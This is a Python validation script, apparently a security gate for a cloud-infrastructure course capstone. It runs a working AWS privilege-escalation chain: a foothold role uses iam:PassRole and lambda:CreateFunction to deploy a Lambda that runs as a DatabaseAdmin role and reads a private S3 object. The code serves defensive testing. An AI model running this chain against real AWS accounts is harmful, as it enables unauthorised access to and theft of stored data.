#!/usr/bin/env python3
"""
Runtime exploit-validation for the capstone IaC gate.

Attack class in scope (the only one): an actor who holds the low-privilege EC2
*foothold* role attempts to escalate via

    iam:PassRole + lambda:CreateFunction  ->  invoke a Lambda that runs AS the
    privileged DatabaseAdmin role  ->  read the private target S3 bucket.

This runs ON the foothold instance (execution model A), so it uses the instance
role credentials from IMDS via boto3's default credential chain. It exercises
the same API calls an attacker would and emits a binary, evidence-based verdict:

    bucket data retrieved  -> VULNERABLE (exit 2, build fails)
    chain blocked          -> SECURE     (exit 0, build passes)
    harness failure        -> ERROR      (exit 3)  # never reported as SECURE

Only actual exfiltration of the synthetic object counts as VULNERABLE. No
heuristics.
"""
from __future__ import annotations

import argparse
import io
import json
import sys
import time
import uuid
import zipfile
from datetime import datetime, timezone

import boto3
from botocore.config import Config
from botocore.exceptions import ClientError, WaiterError

EXIT_SECURE = 0
EXIT_VULNERABLE = 2
EXIT_ERROR = 3

SENTINEL = "CAPSTONE-SYNTHETIC-DATA-EXFIL-CONFIRMED"

# Payload executed inside Lambda, running as the DatabaseAdmin role. It reads
# the target object and returns it, so the caller can confirm exfiltration.
LAMBDA_SRC = (
    "import boto3\n"
    "\n"
    "def handler(event, context):\n"
    "    s3 = boto3.client('s3')\n"
    "    obj = s3.get_object(Bucket=event['bucket'], Key=event['key'])\n"
    "    body = obj['Body'].read().decode('utf-8', 'replace')\n"
    "    return {'ok': True, 'bytes': len(body), 'content': body[:4096]}\n"
)


def _now() -> str:
    return datetime.now(timezone.utc).isoformat()


def _build_zip() -> bytes:
    """In-memory deployment package containing lambda_function.py."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("lambda_function.py", LAMBDA_SRC)
    return buf.getvalue()


def _classify(err: ClientError) -> str:
    """Map a botocore error to WHY the step was blocked, for the report."""
    code = err.response.get("Error", {}).get("Code", "")
    msg = err.response.get("Error", {}).get("Message", "").lower()
    if "passrole" in msg:
        return "blocked_passrole"        # PassRole scoped/conditioned/removed
    # Match only the real Lambda trust failure ("The role defined for the
    # function cannot be assumed by Lambda."). Do NOT match a bare "assume":
    # every denial message embeds the caller ARN "...:assumed-role/...", which
    # would mislabel an ordinary permissions denial as a trust failure.
    if "cannot be assumed" in msg:
        return "blocked_trust"           # DatabaseAdmin trust disallows Lambda
    if "createfunction" in msg:
        return "blocked_createfunction"  # lambda:CreateFunction removed
    if code in ("AccessDenied", "AccessDeniedException"):
        return "blocked_access_denied"
    return f"error:{code}"


def _transient(kind: str) -> bool:
    """IAM is eventually consistent: a just-created role/policy/trust can take a
    short while to propagate. These classes may be transient right after apply,
    so we retry them within a bounded budget before concluding SECURE."""
    return kind in ("blocked_trust", "blocked_passrole", "blocked_access_denied")


def main() -> int:
    p = argparse.ArgumentParser(description="Capstone runtime exploit validator")
    p.add_argument("--bucket", required=True, help="Target S3 bucket name")
    p.add_argument("--role-arn", required=True, help="DatabaseAdmin role ARN to pass to Lambda")
    p.add_argument("--key", default="customers.json", help="Target object key")
    p.add_argument("--region", default=None, help="AWS region (defaults to environment)")
    p.add_argument("--max-propagation-seconds", type=int, default=120,
                   help="Bounded retry budget for IAM propagation on CreateFunction")
    args = p.parse_args()

    report: dict = {
        "started": _now(),
        "target": {"bucket": args.bucket, "key": args.key, "role_arn": args.role_arn},
        "steps": [],
        "verdict": None,
    }

    def step(name: str, **kw) -> None:
        report["steps"].append({"step": name, "at": _now(), **kw})

    cfg = Config(retries={"max_attempts": 3, "mode": "standard"})
    session = boto3.session.Session(region_name=args.region)
    s3 = session.client("s3", config=cfg)
    lam = session.client("lambda", config=cfg)
    sts = session.client("sts", config=cfg)

    rc = EXIT_ERROR
    created = False
    fn_name: str | None = None

    try:
        # Who are we? (Should be the foothold role via IMDS.)
        try:
            ident = sts.get_caller_identity()
            step("identity", arn=ident.get("Arn"))
        except ClientError as e:
            step("identity", result="ERROR", detail=str(e))
            report["verdict"] = "ERROR"
            return EXIT_ERROR

        # --- Step 1: the foothold must NOT be able to read the bucket directly.
        t0 = time.time()
        try:
            obj = s3.get_object(Bucket=args.bucket, Key=args.key)
            body = obj["Body"].read().decode("utf-8", "replace")
            # Unexpected for these scenarios: direct read is a vuln on its own.
            step("direct_read", result="ALLOWED", bytes=len(body),
                 seconds=round(time.time() - t0, 2))
            report["verdict"] = "VULNERABLE"
            report["method"] = "direct_read"
            return EXIT_VULNERABLE
        except ClientError as e:
            step("direct_read", result="DENIED", reason=_classify(e),
                 seconds=round(time.time() - t0, 2))

        # --- Step 2: create a Lambda that runs AS the DatabaseAdmin role.
        fn_name = f"capstone-validator-{uuid.uuid4().hex[:12]}"
        zip_bytes = _build_zip()
        deadline = time.time() + args.max_propagation_seconds
        attempt = 0
        while True:
            attempt += 1
            try:
                lam.create_function(
                    FunctionName=fn_name,
                    Runtime="python3.12",
                    Role=args.role_arn,
                    Handler="lambda_function.handler",
                    Code={"ZipFile": zip_bytes},
                    Timeout=30,
                    MemorySize=128,
                    Publish=True,
                )
                created = True
                step("create_function", result="SUCCESS", attempts=attempt, function=fn_name)
                break
            except ClientError as e:
                kind = _classify(e)
                if _transient(kind) and time.time() < deadline:
                    time.sleep(min(10, 2 * attempt))
                    continue
                step("create_function", result="BLOCKED", reason=kind, attempts=attempt,
                     detail=e.response.get("Error", {}).get("Message", ""))
                report["verdict"] = "SECURE"
                report["blocked_at"] = "create_function"
                report["blocked_reason"] = kind
                return EXIT_SECURE

        # --- Step 3: wait until the function is active.
        try:
            lam.get_waiter("function_active_v2").wait(
                FunctionName=fn_name, WaiterConfig={"Delay": 3, "MaxAttempts": 20}
            )
            step("function_active", result="ACTIVE")
        except WaiterError as e:
            step("function_active", result="ERROR", detail=str(e))
            report["verdict"] = "ERROR"
            return EXIT_ERROR

        # --- Step 4: invoke -> the function reads the bucket as DatabaseAdmin.
        t0 = time.time()
        try:
            resp = lam.invoke(
                FunctionName=fn_name,
                InvocationType="RequestResponse",
                Payload=json.dumps({"bucket": args.bucket, "key": args.key}).encode(),
            )
        except ClientError as e:
            step("invoke", result="BLOCKED", reason=_classify(e),
                 detail=e.response.get("Error", {}).get("Message", ""))
            report["verdict"] = "SECURE"
            report["blocked_at"] = "invoke"
            return EXIT_SECURE

        payload = resp["Payload"].read().decode("utf-8", "replace")
        fn_error = resp.get("FunctionError")
        step("invoke", result="DONE", function_error=fn_error,
             seconds=round(time.time() - t0, 2), payload=payload[:2000])

        if fn_error is None and SENTINEL in payload:
            report["verdict"] = "VULNERABLE"
            report["method"] = "passrole_lambda_chain"
            rc = EXIT_VULNERABLE
        else:
            # The function ran but did not return the synthetic data (e.g. the
            # role it assumed cannot read the bucket). No exfiltration -> SECURE.
            report["verdict"] = "SECURE"
            report["blocked_at"] = "invoke"
            rc = EXIT_SECURE
        return rc

    finally:
        if created and fn_name:
            try:
                lam.delete_function(FunctionName=fn_name)
                step("cleanup", result="DELETED", function=fn_name)
            except ClientError as e:
                step("cleanup", result="ERROR", detail=str(e))
        report["finished"] = _now()
        print(json.dumps(report, indent=2))


if __name__ == "__main__":
    try:
        sys.exit(main())
    except Exception as exc:  # top-level guard: a crash must never read as SECURE
        print(json.dumps({"verdict": "ERROR", "exception": repr(exc)}, indent=2))
        sys.exit(EXIT_ERROR)
